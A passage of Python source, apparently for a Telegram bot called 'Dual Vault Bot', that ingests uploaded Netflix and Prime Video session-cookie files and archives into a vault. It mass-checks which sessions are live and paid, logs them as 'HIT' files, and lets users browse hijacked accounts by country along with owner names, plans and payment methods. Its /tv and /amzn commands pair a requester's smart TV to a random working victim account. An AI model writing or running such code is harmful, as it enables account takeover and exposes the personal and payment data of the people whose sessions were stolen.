        "status": "HIT" if paid else "FREE",
        "user": det.get("account_name") or "unknown",
        "country": det.get("country", "XX"),
        "plan": det.get("plan", "Prime Video"),
        "payment": det.get("payment_method"),
        "profiles": det.get("profiles"),
        "paid": paid, "raw": ns_raw, "error": None,
    }


def _check_nflx(path):
    try: raw = path.read_text(encoding="utf-8", errors="replace")
    except Exception as e: return {"file": path.name, "kind": "nflx", "status": "ERR", "error": str(e)[:60]}
    ck = nf_extract_dict(raw)
    if not ck: return {"file": path.name, "kind": "nflx", "status": "DEAD", "error": "no NetflixId"}
    info = nf_check_account(ck)
    if not info: return {"file": path.name, "kind": "nflx", "status": "DEAD", "error": "login dead"}
    paid = bool(info.get("plan")) or bool(info.get("has_token"))
    ns_raw = nf_to_netscape(ck)
    return {
        "file": path.name, "kind": "nflx",
        "status": "HIT" if paid else "FREE",
        "user": info.get("email") or path.stem[:28] or "unknown",
        "country": info.get("country", "XX"),
        "plan": info.get("plan") or ("paid" if info.get("has_token") else "no-plan"),
        "payment": None, "profiles": None,
        "paid": paid, "raw": ns_raw, "error": None,
    }


def _check_one(path, kind):
    try:
        return _check_amzn(path) if kind == "amzn" else _check_nflx(path)
    except Exception as e:
        return {"file": path.name, "kind": kind, "status": "ERR", "error": str(e)[:60]}


def _save_hit(item):
    try:
        HITS_DIR.mkdir(parents=True, exist_ok=True)
        fname = (f"{sanitize(item.get('kind','x'))}-"
                 f"{sanitize(item.get('user','u'))}-"
                 f"{sanitize(item.get('country','XX'))}-"
                 f"{sanitize(item.get('file','f'))}.txt")
        (HITS_DIR / fname).write_text(item.get("raw", ""), encoding="utf-8")
    except Exception: pass


def _list_kind(service):
    if service == "amzn":
        return sorted(VAULT_AMZN.glob("*.txt"))
    return sorted(list(VAULT_NFLX.glob("*.txt")) + list(VAULT_NFLX.glob("*.json")))


def _analyze_service(service):
    files = _list_kind(service)
    if not files: return []
    items = []
    with ThreadPoolExecutor(max_workers=CHECK_WORKERS) as pool:
        futs = [pool.submit(_check_one, f, service) for f in files]
        for fut in as_completed(futs):
            try: r = fut.result()
            except Exception: continue
            if r.get("status") == "HIT":
                items.append(r)
                _save_hit(r)
    STATS["checks"] += len(files)
    STATS["hits"]   += len(items)
    return items


def ensure_cache(service, force=False):
    c = _VAULT_CACHE.get(service)
    if not c: return []
    now = time.time()
    if not force and c["items"] and (now - c["ts"] < CACHE_TTL):
        return c["items"]
    try: items = _analyze_service(service)
    except Exception as e:
        log.warning(f"analyze {service}: {e}"); items = []
    _VAULT_CACHE[service] = {"ts": time.time(), "items": items}
    return items


# ===========================================================================
# Archive extraction — zip + rar
# ===========================================================================
def _safe_extract_zip(zip_path, dest, max_files=500, max_size=200*1024*1024):
    files = 0; total = 0; root = dest.resolve()
    try:
        with zipfile.ZipFile(zip_path) as zf:
            for info in zf.infolist():
                if info.is_dir() or files >= max_files: continue
                if total + info.file_size > max_size: continue
                parts = [p for p in info.filename.replace("\\", "/").split("/")
                         if p and p not in (".", "..")]
                if not parts: continue
                target = root
                for p in parts: target = target / p
                try: target = target.resolve()
                except Exception: continue
                if not str(target).startswith(str(root) + os.sep): continue
                target.parent.mkdir(parents=True, exist_ok=True)
                with zf.open(info) as src, open(target, "wb") as dst:
                    shutil.copyfileobj(src, dst, length=2_097_152)
                files += 1; total += info.file_size
    except Exception as e:
        log.warning(f"zip extract: {e}")
    return files, total


def _safe_extract_rar(rar_path, dest):
    """Try rarfile → unrar → 7z → bsdtar."""
    dest.mkdir(parents=True, exist_ok=True)
    root = dest.resolve()

    if HAS_RARFILE and rarfile:
        try:
            with rarfile.RarFile(str(rar_path)) as rf:
                rf.extractall(str(dest))
            # sanitize
            files = 0; total = 0
            for f in dest.rglob("*"):
                if not f.is_file(): continue
                try: f = f.resolve()
                except Exception: continue
                if not str(f).startswith(str(root) + os.sep):
                    try: f.unlink()
                    except: pass
                    continue
                files += 1
                try: total += f.stat().st_size
                except: pass
            return files, total
        except Exception as e:
            log.debug(f"rarfile failed: {e}")

    cmds = [
        ["unrar", "x", "-y", str(rar_path), str(dest) + "/"],
        ["7z", "x", "-y", f"-o{dest}", str(rar_path)],
        ["7za", "x", "-y", f"-o{dest}", str(rar_path)],
        ["bsdtar", "-xf", str(rar_path), "-C", str(dest)],
    ]
    for cmd in cmds:
        try:
            if subprocess.run(cmd, capture_output=True, timeout=120).returncode == 0:
                files = 0; total = 0
                for f in dest.rglob("*"):
                    if f.is_file():
                        files += 1
                        try: total += f.stat().st_size
                        except: pass
                return files, total
        except Exception: continue
    return 0, 0


def _save_cookie_file(raw, path, service):
    """Save to vault in PURE netscape format only."""
    if service == "amzn":
        ns = normalize_to_netscape(raw)
        jar = parse_netscape_cookies(ns)
        if not jar or not has_session(jar): return None
        dest = _unique_path(VAULT_AMZN, path.stem, ".txt")
        try: dest.write_text(ns, encoding="utf-8")
        except Exception: return None
        return dest
    else:
        ck = nf_extract_dict(raw)
        if not ck: return None
        ns = nf_to_netscape(ck)
        dest = _unique_path(VAULT_NFLX, path.stem, ".txt")
        try: dest.write_text(ns, encoding="utf-8")
        except Exception: return None
        return dest


# ===========================================================================
# Upload pipeline
# ===========================================================================
def _analyze_and_save_file(path):
    """Returns dict with line + kind + saved."""
    try: raw = path.read_text(encoding="utf-8", errors="replace")
    except Exception as e: return {"line": f"✗ {path.name}: read ({e})", "saved": False}
    # try netflix first (distinctive keys)
    nf = nf_extract_dict(raw)
    if nf:
        saved = _save_cookie_file(raw, path, "nflx")
        if saved:
            return {"line": f"✓ {path.name}: nflx ({len(nf)} ck) → {saved.name}", "saved": True}
    # try amazon
    saved = _save_cookie_file(raw, path, "amzn")
    if saved:
        ns = normalize_to_netscape(raw)
        jar = parse_netscape_cookies(ns)
        return {"line": f"✓ {path.name}: amzn ({len(jar)} ck) → {saved.name}", "saved": True}
    return {"line": f"✗ {path.name}: no cookies found", "saved": False}


def _analyze_files_parallel(files):
    results = {}
    if not files: return results
    workers = min(12, max(1, len(files)))
    with ThreadPoolExecutor(max_workers=workers) as pool:
        futs = {pool.submit(_analyze_and_save_file, f): f for f in files}
        for fut in as_completed(futs, timeout=240):
            f = futs[fut]
            try: results[f.name] = fut.result()
            except Exception as e:
                results[f.name] = {"line": f"✗ {f.name}: {e}", "saved": False}
    return results


def _process_archive(archive_path):
    """Extract zip/rar, analyze all .txt/.json inside."""
    name = archive_path.name.lower()
    workdir = UPLOAD_DIR / f"_x_{int(time.time())}_{random.randint(0, 0xFFFF)}"
    workdir.mkdir(parents=True, exist_ok=True)
    try:
        if name.endswith(".zip"):
            files, size = _safe_extract_zip(archive_path, workdir)
        elif name.endswith(".rar"):
            files, size = _safe_extract_rar(archive_path, workdir)
        else:
            return f"❌ unknown archive: {archive_path.name}"
        if files == 0:
            return f"❌ {archive_path.name}: nothing extracted (missing unrar/7z binary?)"
        cands = [f for f in workdir.rglob("*")
                 if f.is_file() and f.suffix.lower() in (".txt", ".json")]
        if not cands:
            return f"📦 {archive_path.name}: {files} file(s) but no .txt/.json inside"
        results = _analyze_files_parallel(cands)
        saved = sum(1 for r in results.values() if r.get("saved"))
        lines = [f"📦 {archive_path.name}"]
        lines.append(f"  extracted: {files} file(s), {size//1024} KB")
        lines.append(f"  cookies: {len(cands)}  →  saved: {saved}")
        lines.append("")
        for f in cands[:30]:
            lines.append(results.get(f.name, {}).get("line", f"✗ {f.name}"))
        if len(cands) > 30:
            lines.append(f"… +{len(cands)-30} more")
        _VAULT_CACHE["amzn"]["ts"] = 0
        _VAULT_CACHE["nflx"]["ts"] = 0
        return "\n".join(lines)
    finally:
        shutil.rmtree(workdir, ignore_errors=True)


# ===========================================================================
# ANIMATION
# ===========================================================================
SPIN_FRAMES = ["⠋", "⠙", "⠹", "⠸", "⠼", "⠴", "⠦", "⠧", "⠇", "⠏"]
BAR_WIDTH = 12

async def animate_spinner(client, chat_id, msg_id, stop_event, label):
    idx = 0
    start = time.time()
    while not stop_event.is_set():
        elapsed = int(time.time() - start)
        frame = SPIN_FRAMES[idx % len(SPIN_FRAMES)]
        try:
            await client.edit_message_text(chat_id, msg_id,
                f"{frame} {label}\n\n⏱ {elapsed}s  ·  {CHECK_WORKERS} threads")
        except Exception: pass
        idx += 1
        await asyncio.sleep(0.4)


async def animate_progress(client, chat_id, msg_id, stop_event, label, get_progress):
    """Progress bar driven by a callable returning (done, total)."""
    idx = 0
    start = time.time()
    while not stop_event.is_set():
        done, total = get_progress()
        pct = (done / total * 100) if total else 0
        filled = int(BAR_WIDTH * pct / 100)
        bar = "█" * filled + "░" * (BAR_WIDTH - filled)
        frame = SPIN_FRAMES[idx % len(SPIN_FRAMES)]
        elapsed = int(time.time() - start)
        try:
            await client.edit_message_text(chat_id, msg_id,
                f"{frame} {label}\n"
                f"`{bar}` {done}/{total}  ({pct:.0f}%)\n\n"
                f"⏱ {elapsed}s  ·  {CHECK_WORKERS} threads")
        except Exception: pass
        idx += 1
        await asyncio.sleep(0.5)


# ===========================================================================
# Keyboard builders
# ===========================================================================
def kb_main(uid):
    rows = [[InlineKeyboardButton("🔍 Browse Vault", callback_data="br")]]
    if is_privileged(uid):
        rows.append([
            InlineKeyboardButton("📊 Stats", callback_data="stats"),
            InlineKeyboardButton("🩺 Health", callback_data="health"),
        ])
    rows.append([InlineKeyboardButton("❓ Help", callback_data="help")])
    return InlineKeyboardMarkup(rows)


def kb_browse():
    a_n = len(_VAULT_CACHE["amzn"]["items"])
    n_n = len(_VAULT_CACHE["nflx"]["items"])
    return InlineKeyboardMarkup([
        [InlineKeyboardButton(f"📺 PrimeVideo ({a_n})", callback_data="b:amzn")],
        [InlineKeyboardButton(f"🎬 Netflix ({n_n})", callback_data="b:nflx")],
        [InlineKeyboardButton("🔄 Refresh vault", callback_data="rf")],
        [InlineKeyboardButton("⬅️ Back", callback_data="mn")],
    ])


def kb_countries(svc, countries):
    rows = []; row = []
    for cc, cnt in sorted(countries.items(), key=lambda kv: (-kv[1], kv[0])):
        row.append(InlineKeyboardButton(f"{cc} ({cnt})", callback_data=f"c:{svc}:{cc}"))
        if len(row) == 3: rows.append(row); row = []
    if row: rows.append(row)
    rows.append([InlineKeyboardButton("⬅️ Back", callback_data="br")])
    return InlineKeyboardMarkup(rows)


def kb_accounts(svc, country, accounts):
    rows = []
    for it in accounts[:40]:
        h = hashlib.md5(it["file"].encode()).hexdigest()[:10]
        user = (it.get("user") or "unknown")[:22]
        plan = (it.get("plan") or "?")[:18]
        rows.append([InlineKeyboardButton(f"👤 {user} — {plan}", callback_data=f"a:{svc}:{h}")])
    if len(accounts) > 40:
        rows.append([InlineKeyboardButton(f"… +{len(accounts)-40} more", callback_data="noop")])
    rows.append([InlineKeyboardButton("⬅️ Back", callback_data=f"b:{svc}")])
    return InlineKeyboardMarkup(rows)


def kb_back(target="mn"):
    return InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Back", callback_data=target)]])


# ===========================================================================
# cbgram client
# ===========================================================================
app = Client("axiom_bot", bot_token=BOT_TOKEN, api_id=API_ID,
             api_hash=API_HASH, workers=CHECK_WORKERS)


def _display(msg):
    u = msg.from_user
    if u.username: return f"@{u.username}"
    return u.first_name or f"user_{u.id}"


# ===========================================================================
# Commands
# ===========================================================================
@app.on_message(filters.command("start") | filters.command("menu"))
async def cmd_start(client, message):
    uid = message.from_user.id
    priv = is_privileged(uid)
    a_n = len(_VAULT_CACHE["amzn"]["items"])
    n_n = len(_VAULT_CACHE["nflx"]["items"])
    text = (
        f"👋 Hey {_display(message)}!\n\n"
        f"🎬 Dual Vault Bot\n"
        f"📺 PrimeVideo + 🎬 Netflix\n\n"
        f"🔒 {'privileged ✓' if priv else 'guest'}\n\n"
        f"📦 cached working\n"
        f"  📺 PrimeVideo: {a_n}\n"
        f"  🎬 Netflix:   {n_n}\n\n"
        f"Send .txt / .zip / .rar to feed the vault\n"
        f"Tap below to browse:"
    )
    await message.reply_text(text, reply_markup=kb_main(uid))


@app.on_message(filters.command("browse"))
async def cmd_browse(client, message):
    await message.reply_text("🔍 Browse Vault\n\nTap a service:", reply_markup=kb_browse())


@app.on_message(filters.command("amzn"))
async def cmd_amzn(client, message):
    parts = message.text.split()
    if len(parts) < 3 or parts[1].upper() != "TV":
        await message.reply_text("Usage: /amzn TV <6-char-code>"); return
    code = re.sub(r"[^A-Za-z0-9]", "", parts[2]).upper()
    if len(code) != 6:
        await message.reply_text("❌ code must be 6 alphanumeric"); return
    files = _list_kind("amzn")
    if not files:
        await message.reply_text("❌ vault empty"); return

    status = await message.reply_text(f"🔎 searching {min(len(files), 40)} cookie(s)…")
    stop = asyncio.Event()
    anim = asyncio.create_task(animate_spinner(client, message.chat.id, status.id, stop, "PrimeVideo activation"))

    def _work():
        random.shuffle(files); pool = files[:40]
        winner = None
        for f in pool:
            try:
                raw = f.read_text(encoding="utf-8", errors="ignore")
                jar = parse_netscape_cookies(normalize_to_netscape(raw))
                if not has_session(jar): continue
                chk = validate_session(jar)
                if not chk.get("valid"): continue
                winner = (f, jar, raw); break
            except Exception: continue
        if not winner: return None
        f, jar, raw = winner
        det = fetch_subscription_details(jar)
        res = pair_smart_tv(jar, code)
        res["_country"] = det.get("country", "?")
        res["_plan"] = det.get("plan", "?")
        res["_file"] = f.name
        return res

    try: res = await asyncio.to_thread(_work)
    finally:
        stop.set(); await asyncio.sleep(0.4)

    if res and res.get("success"):
        STATS["logins"] += 1; STATS["ok"] += 1
        text = (f"✅ TV ACTIVATED\ncode: {code}\n"
                f"country: {res.get('_country','?')}\n"
                f"plan: {res.get('_plan','?')}")
    elif res:
        text = f"❌ failed\ncode: {code}\nerror: {res.get('error','?')}"
    else:
        text = "❌ no valid amzn cookie"
    await client.edit_message_text(message.chat.id, status.id, text)


@app.on_message(filters.command("tv") | filters.command("nflx"))
async def cmd_tv(client, message):
    parts = message.text.split()
    args = parts[1:]
    if parts[0].lower().endswith("nflx") and args and args[0].upper() == "TV":
        args = args[1:]
    if not args:
        await message.reply_text("Usage: /tv <8-digit-code>"); return
    code = re.sub(r"\D", "", args[0])
    if len(code) != 8:
        await message.reply_text("❌ code must be 8 digits"); return
    files = _list_kind("nflx")
    if not files:
        await message.reply_text("❌ vault empty"); return

    status = await message.reply_text(f"🔎 Netflix TV — code {code}\nsearching vault…")
    stop = asyncio.Event()
    anim = asyncio.create_task(animate_spinner(client, message.chat.id, status.id, stop, "Netflix activation"))

    def _work():
        random.shuffle(files); pool = files[:30]
        for f in pool:
            try:
                raw = f.read_text(encoding="utf-8", errors="ignore")
                ck = nf_extract_dict(raw)
                if not ck: continue
                info = nf_check_account(ck)
                if not info: continue
                res = nf_activate_tv2(ck, code)
                res["_country"] = info.get("country", "?")
                res["_plan"] = info.get("plan") or "paid"
                return res
            except Exception: continue
        return None

    try: res = await asyncio.to_thread(_work)
    finally:
        stop.set(); await asyncio.sleep(0.4)

    if res and res.get("success"):
        STATS["logins"] += 1; STATS["ok"] += 1
        text = (f"✅ TV ACTIVATED\ncode: {code}\n"
                f"country: {res.get('_country','?')}\nplan: {res.get('_plan','?')}")
    elif res:
        text = f"❌ failed\ncode: {code}\nerror: {res.get('error','?')}"
    else:
        text = "❌ no working netflix cookie"
    await client.edit_message_text(message.chat.id, status.id, text)


@app.on_message(filters.command("check"))
async def cmd_check(client, message):
    uid = message.from_user.id
    if not is_privileged(uid):
        await message.reply_text("🚫 not authorized"); return
    args = message.text.split()[1:]
    kind = "all"
    if args and args[0].lower() in ("amzn", "nflx", "all"):
        kind = args[0].lower()

    services = ["amzn", "nflx"] if kind == "all" else [kind]
    total = sum(len(_list_kind(s)) for s in services)
    if total == 0:
        await message.reply_text(f"📊 {kind}: vault empty"); return

    progress = {"done": 0, "total": total}
    def get_prog(): return (progress["done"], progress["total"])

    status = await message.reply_text(f"🔎 analyzing {total} cookie(s)…")
    stop = asyncio.Event()
    anim = asyncio.create_task(
        animate_progress(client, message.chat.id, status.id, stop, "Check vault", get_prog))

    t0 = time.time()
    results = {}
    try:
        for s in services:
            progress["done_svc"] = s
            await asyncio.to_thread(ensure_cache, s, True)
            results[s] = _VAULT_CACHE[s]["items"]
            progress["done"] += len(_list_kind(s))
    finally:
        stop.set(); await asyncio.sleep(0.4)
    elapsed = time.time() - t0

    lines = [f"📊 ANALYSIS — {kind}", ""]
    for s in services:
        items = results.get(s, [])
        label = "PrimeVideo" if s == "amzn" else "Netflix"
        lines.append(f"=== {label} ({len(items)} working) ===")
        for h in items[:20]:
            lines.append(f"• {h.get('user','?')} | {h.get('country','?')} | {h.get('plan','?')}")
        if len(items) > 20:
            lines.append(f"… +{len(items)-20} more")
        lines.append("")
    lines.append(f"⏱ {elapsed:.1f}s @ {CHECK_WORKERS} threads")
    await client.edit_message_text(message.chat.id, status.id, "\n".join(lines),
                                    reply_markup=kb_back("mn"))


@app.on_message(filters.command("stats"))
async def cmd_stats(client, message):
    uid = message.from_user.id
    if not is_privileged(uid):
        await message.reply_text("🚫 not authorized"); return

    a_total = len(_list_kind("amzn"))
    n_total = len(_list_kind("nflx"))
    total = a_total + n_total
    if total == 0:
        await message.reply_text("📊 stats\nvault empty"); return

    progress = {"done": 0, "total": total}
    def get_prog(): return (progress["done"], progress["total"])

    status = await message.reply_text(f"📊 analyzing {total} cookie(s)…")
    stop = asyncio.Event()
    anim = asyncio.create_task(
        animate_progress(client, message.chat.id, status.id, stop, "Stats analysis", get_prog))

    t0 = time.time()
    try:
        amzn_items = await asyncio.to_thread(ensure_cache, "amzn", True)
        progress["done"] = a_total
        nflx_items = await asyncio.to_thread(ensure_cache, "nflx", True)
        progress["done"] = total
    finally:
        stop.set(); await asyncio.sleep(0.4)
    elapsed = time.time() - t0

    lines = [
        "📊 STATS — working only",
        "",
        f"amzn: {a_total} → ✅ {len(amzn_items)}",
        f"nflx: {n_total} → ✅ {len(nflx_items)}",
        f"total: {total} → ✅ {len(amzn_items)+len(nflx_items)}",
        "",
    ]
    if amzn_items:
        lines.append(f"=== PrimeVideo ({len(amzn_items)}) ===")
        for h in amzn_items[:20]:
            lines.append(f"• {h.get('user','?')} | {h.get('country','?')} | {h.get('plan','?')}")
        if len(amzn_items) > 20: lines.append(f"… +{len(amzn_items)-20}")
    else:
        lines.append("PrimeVideo: 0")
    lines.append("")
    if nflx_items:
        lines.append(f"=== Netflix ({len(nflx_items)}) ===")
        for h in nflx_items[:20]:
            lines.append(f"• {h.get('user','?')} | {h.get('country','?')} | {h.get('plan','?')}")
        if len(nflx_items) > 20: lines.append(f"… +{len(nflx_items)-20}")
    else:
        lines.append("Netflix: 0")
    lines.append("")
    lines.append(f"⏱ {elapsed:.1f}s @ {CHECK_WORKERS} threads")
    await client.edit_message_text(message.chat.id, status.id, "\n".join(lines),
                                    reply_markup=kb_back("mn"))


@app.on_message(filters.command("health") | filters.command("status"))
async def cmd_health(client, message):
    uid = message.from_user.id
    if not is_privileged(uid):
        await message.reply_text("🚫 not authorized"); return
    status = await message.reply_text("⏳ probing…")
    stop = asyncio.Event()
    anim = asyncio.create_task(animate_spinner(client, message.chat.id, status.id, stop, "Health"))
    try: text = await asyncio.to_thread(_format_health)
    finally:
        stop.set(); await asyncio.sleep(0.4)
    await client.edit_message_text(message.chat.id, status.id, text,
                                    reply_markup=kb_back("mn"))


@app.on_message(filters.command("files"))
async def cmd_files(client, message):
    uid = message.from_user.id
    if not is_privileged(uid):
        await message.reply_text("🚫 not authorized"); return
    amzn = _list_kind("amzn"); nf = _list_kind("nflx")
    lines = [f"📁 vaults", f"  amzn: {len(amzn)}", f"  nflx: {len(nf)}"]
    for label, arr in (("amzn", amzn), ("nflx", nf)):
        if not arr: continue
        lines.append(f"\n[{label}]")
        for f in arr[:10]:
            try: sz = f.stat().st_size
            except: sz = 0
            lines.append(f"  • {f.name} ({sz} B)")
        if len(arr) > 10: lines.append(f"  … +{len(arr)-10}")
    await message.reply_text("\n".join(lines))


# ===========================================================================
# File upload handler
# ===========================================================================
@app.on_message(filters.document)
async def on_document(client, message):
    doc = message.document
    fname = doc.file_name or "upload.bin"
    size = doc.file_size or 0
    ext = Path(fname).suffix.lower()
    if ext not in (".txt", ".json", ".zip", ".rar"):
        await message.reply_text(f"❌ only .txt/.json/.zip/.rar (got {ext or '?'})"); return
    if size > MAX_UPLOAD_MB * 1024 * 1024:
        await message.reply_text(f"❌ too large: {size//1024//1024} MB (max {MAX_UPLOAD_MB})"); return

    t0 = time.time()
    status = await message.reply_text(f"📥 downloading {fname} ({max(1,size//1024)} KB)…")
    try:
        dest = UPLOAD_DIR / sanitize(fname)
        # cbgram MTProto download — fast path
        await message.download(file_name=str(dest))
        dt = time.time() - t0
        actual_size = dest.stat().st_size if dest.exists() else 0
        speed = (actual_size / 1024) / dt if dt > 0 else 0
        await client.edit_message_text(message.chat.id, status.id,
            f"📦 got {actual_size//1024} KB in {dt:.1f}s ({speed:.0f} KB/s)\nprocessing…")
    except Exception as e:
        await client.edit_message_text(message.chat.id, status.id, f"❌ download: {e}"); return

    stop = asyncio.Event()
    label = "Processing archive" if ext in (".zip", ".rar") else "Analyzing cookie"
    anim = asyncio.create_task(animate_spinner(client, message.chat.id, status.id, stop, label))

    try:
        if ext in (".zip", ".rar"):
            report = await asyncio.to_thread(_process_archive, dest)
        else:
            r = await asyncio.to_thread(_analyze_and_save_file, dest)
            report = f"📄 {dest.name}\n{r['line']}"
            _VAULT_CACHE["amzn"]["ts"] = 0
            _VAULT_CACHE["nflx"]["ts"] = 0
    finally:
        stop.set(); await asyncio.sleep(0.4)

    try: await client.edit_message_text(message.chat.id, status.id, report)
    except Exception:
        # fall back if too long
        for i in range(0, len(report), 4000):
            await message.reply_text(report[i:i+4000])
    try: dest.unlink()
    except: pass


# ===========================================================================
# Callback dispatcher
# ===========================================================================
@app.on_callback_query()
async def on_callback(client, cq):
    data = cq.data or ""
    msg = cq.message
    chat_id = msg.chat.id
    msg_id = msg.id
    uid = cq.from_user.id

    try: await cq.answer()
    except: pass

    try:
        if data == "mn":
            priv = is_privileged(uid)
            a_n = len(_VAULT_CACHE["amzn"]["items"])
            n_n = len(_VAULT_CACHE["nflx"]["items"])
            text = (
                f"🏠 Main Menu\n\n"
                f"👤 {_display(cq)}\n"
                f"🔒 {'privileged ✓' if priv else 'guest'}\n\n"
                f"📦 cached working\n"
                f"  📺 PrimeVideo: {a_n}\n"
                f"  🎬 Netflix:   {n_n}\n\n"
                "Pick an option:"
            )
            await client.edit_message_text(chat_id, msg_id, text, reply_markup=kb_main(uid))

        elif data == "br":
            a_n = len(_VAULT_CACHE["amzn"]["items"])
            n_n = len(_VAULT_CACHE["nflx"]["items"])
            a_age = _age("amzn") or "not loaded"
            n_age = _age("nflx") or "not loaded"
            text = (f"🔍 Browse Vault\n\n"
                    f"📺 PrimeVideo: {a_n} working  ({a_age})\n"
                    f"🎬 Netflix:   {n_n} working  ({n_age})\n\n"
                    "Choose a service:")
            await client.edit_message_text(chat_id, msg_id, text, reply_markup=kb_browse())

        elif data == "rf":
            _VAULT_CACHE["amzn"] = {"ts": 0, "items": []}
            _VAULT_CACHE["nflx"] = {"ts": 0, "items": []}
            await client.edit_message_text(chat_id, msg_id,
                "🔄 cache cleared\n\nchoose a service:",
                reply_markup=kb_browse())

        elif data == "help":
            text = (
                "❓ Help\n\n"
                "🎬 Dual Vault Bot\n\n"
                "📋 commands\n"
                "/start  /menu  /browse\n"
                "/amzn TV <6char>   — PrimeVideo\n"
                "/tv <8digit>       — Netflix TV\n"
                "/check  — analysis (privileged)\n"
                "/health — VPS health (privileged)\n"
                "/files  — vault files (privileged)\n"
                "/stats  — working accounts\n\n"
                "📤 send .txt/.json/.zip/.rar\n"
                "    nflx saved only if paid-live\n"
                "    all outputs are Netscape format"
            )
            await client.edit_message_text(chat_id, msg_id, text, reply_markup=kb_back("mn"))

        elif data == "stats":
            if not is_privileged(uid):
                await cq.answer("not authorized", show_alert=True); return
            await client.edit_message_text(chat_id, msg_id, "📊 analyzing…")
            a_t = len(_list_kind("amzn")); n_t = len(_list_kind("nflx"))
            amzn_items = await asyncio.to_thread(ensure_cache, "amzn", True)
            nflx_items = await asyncio.to_thread(ensure_cache, "nflx", True)
            lines = [
                "📊 STATS",
                f"amzn: {a_t} → ✅ {len(amzn_items)}",
                f"nflx: {n_t} → ✅ {len(nflx_items)}",
                "",
            ]
            for label, items in (("PrimeVideo", amzn_items), ("Netflix", nflx_items)):
                lines.append(f"=== {label} ({len(items)}) ===")
                for h in items[:15]:
                    lines.append(f"• {h.get('user','?')} | {h.get('country','?')} | {h.get('plan','?')}")
                if len(items) > 15: lines.append(f"… +{len(items)-15}")
                lines.append("")
            await client.edit_message_text(chat_id, msg_id, "\n".join(lines),
                                            reply_markup=kb_back("mn"))

        elif data == "health":
            if not is_privileged(uid):
                await cq.answer("not authorized", show_alert=True); return
            await client.edit_message_text(chat_id, msg_id, "⏳ probing…")
            text = await asyncio.to_thread(_format_health)
            await client.edit_message_text(chat_id, msg_id, text, reply_markup=kb_back("mn"))

        elif data.startswith("b:"):
            svc = data[2:]
            if svc not in ("amzn", "nflx"): return
            label = "PrimeVideo" if svc == "amzn" else "Netflix"
            await client.edit_message_text(chat_id, msg_id,
                f"⏳ analyzing {label} vault…")
            items = await asyncio.to_thread(ensure_cache, svc, False)
            if not items:
                await client.edit_message_text(chat_id, msg_id,
                    f"📭 no working {label} accounts", reply_markup=kb_back("br")); return
            countries = {}
            for it in items:
                cc = (it.get("country") or "??").upper()
                countries[cc] = countries.get(cc, 0) + 1
            text = (f"🌍 {label} — {len(items)} working\n"
                    f"across {len(countries)} countries\n\n"
                    "Pick a country:")
            await client.edit_message_text(chat_id, msg_id, text,
                                            reply_markup=kb_countries(svc, countries))

        elif data.startswith("c:"):
            parts = data.split(":", 2)
            if len(parts) != 3: return
            svc, country = parts[1], parts[2]
            items = _VAULT_CACHE[svc]["items"]
            in_cc = [i for i in items if (i.get("country") or "??").upper() == country.upper()]
            label = "PrimeVideo" if svc == "amzn" else "Netflix"
            if not in_cc:
                await client.edit_message_text(chat_id, msg_id,
                    f"📭 no {label} in {country}", reply_markup=kb_back(f"b:{svc}")); return
            await client.edit_message_text(chat_id, msg_id,
                f"🌍 {country} — {label}\n{len(in_cc)} working\n\nPick one:",
                reply_markup=kb_accounts(svc, country, in_cc))

        elif data.startswith("a:"):
            parts = data.split(":", 2)
            if len(parts) != 3: return
            svc, h = parts[1], parts[2]
            items = _VAULT_CACHE[svc]["items"]
            match = None
            for it in items:
                if hashlib.md5(it["file"].encode()).hexdigest()[:10] == h:
                    match = it; break
            if not match:
                await client.edit_message_text(chat_id, msg_id,
                    "❌ account not found (refresh)", reply_markup=kb_back(f"b:{svc}")); return
            label = "PrimeVideo" if svc == "amzn" else "Netflix"
            cc = (match.get("country") or "??").upper()
            lines = [
                f"📋 {label} Account",
                "",
                f"🌍 Country : {cc}",
                f"👤 User    : {match.get('user') or 'unknown'}",
                f"📦 Plan    : {match.get('plan') or '?'}",
            ]
            if match.get("payment"): lines.append(f"💳 Payment : {match['payment']}")
            if match.get("profiles"): lines.append(f"👥 Profiles: {match['profiles']}")
            lines.append(f"\n📄 {match.get('file','?')}")
            await client.edit_message_text(chat_id, msg_id, "\n".join(lines),
                reply_markup=InlineKeyboardMarkup([[
                    InlineKeyboardButton("⬅️ Back", callback_data=f"c:{svc}:{cc}"),
                ]]))

        elif data == "noop":
            pass

        else:
            await client.edit_message_text(chat_id, msg_id,
                "🏠 main menu", reply_markup=kb_main(uid))

    except Exception as e:
        log.exception(f"cb {data}")
        try:
            await client.edit_message_text(chat_id, msg_id,
                f"❌ error: {e}", reply_markup=kb_back("mn"))
        except: pass


# ===========================================================================
# Health
# ===========================================================================
@dataclass
class Finding:
    severity: str; area: str; field: str; message: str

def _safe_read(p):
    try: return Path(p).read_text(errors="replace")
    except: return None

def _health() -> list:
    out = []
    raw = _safe_read("/proc/meminfo")
    if raw:
        kv = dict(re.findall(r"(\w+):\s+(\d+)", raw))
        total = int(kv.get("MemTotal",0)); avail = int(kv.get("MemAvailable", kv.get("MemFree",0)))
        if total:
            used = 100.0*(total-avail)/total
            out.append(Finding("FAIL" if used>95 else "WARN" if used>85 else "OK",
                               "memory","ram",f"{used:.1f}% ({avail//1024}M free / {total//1024}M)"))
    try:
        l1,l5,l15 = os.getloadavg(); cores = os.cpu_count() or 1; lpc = l1/cores
        out.append(Finding("FAIL" if lpc>2 else "WARN" if lpc>1 else "OK",
                           "cpu","load",f"{l1:.2f}/{cores}={lpc:.2f}/c (5m {l5:.2f})"))
    except: pass
    for m in ("/", "/var"):
        try:
            if not os.path.ismount(m): continue
            du = shutil.disk_usage(m)
            pct = 100.0*du.used/du.total if du.total else 0
            out.append(Finding("FAIL" if pct>95 else "WARN" if pct>85 else "OK",
                               "disk",m,f"{pct:.1f}% ({du.free//(1024**3)}G free)"))
        except: pass
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.settimeout(2); s.connect(("1.1.1.1", 53)); s.close()
        out.append(Finding("OK","network","socket","ok"))
    except Exception as e:
        out.append(Finding("FAIL","network","socket",str(e)[:40]))
    return out

def _format_health():
    import socket
    fs = _health()
    order = {"FAIL":0,"WARN":1,"OK":2}
    lines = ["=== HEALTH ==="]
    for f in sorted(fs, key=lambda x: order.get(x.severity,3)):
        lines.append(f"[{f.severity}] {f.area:<8} {f.field:<10} {f.message}")
    return "\n".join(lines)


def _age(service):
    c = _VAULT_CACHE.get(service) or {}
    if not c.get("items"): return None
    age = int(time.time() - c.get("ts", 0))
    if age < 60: return f"{age}s"
    if age < 3600: return f"{age//60}m"
    return f"{age//3600}h"


# ===========================================================================
# MAIN
# ===========================================================================
async def _post_init():
    try:
        await app.set_bot_commands([
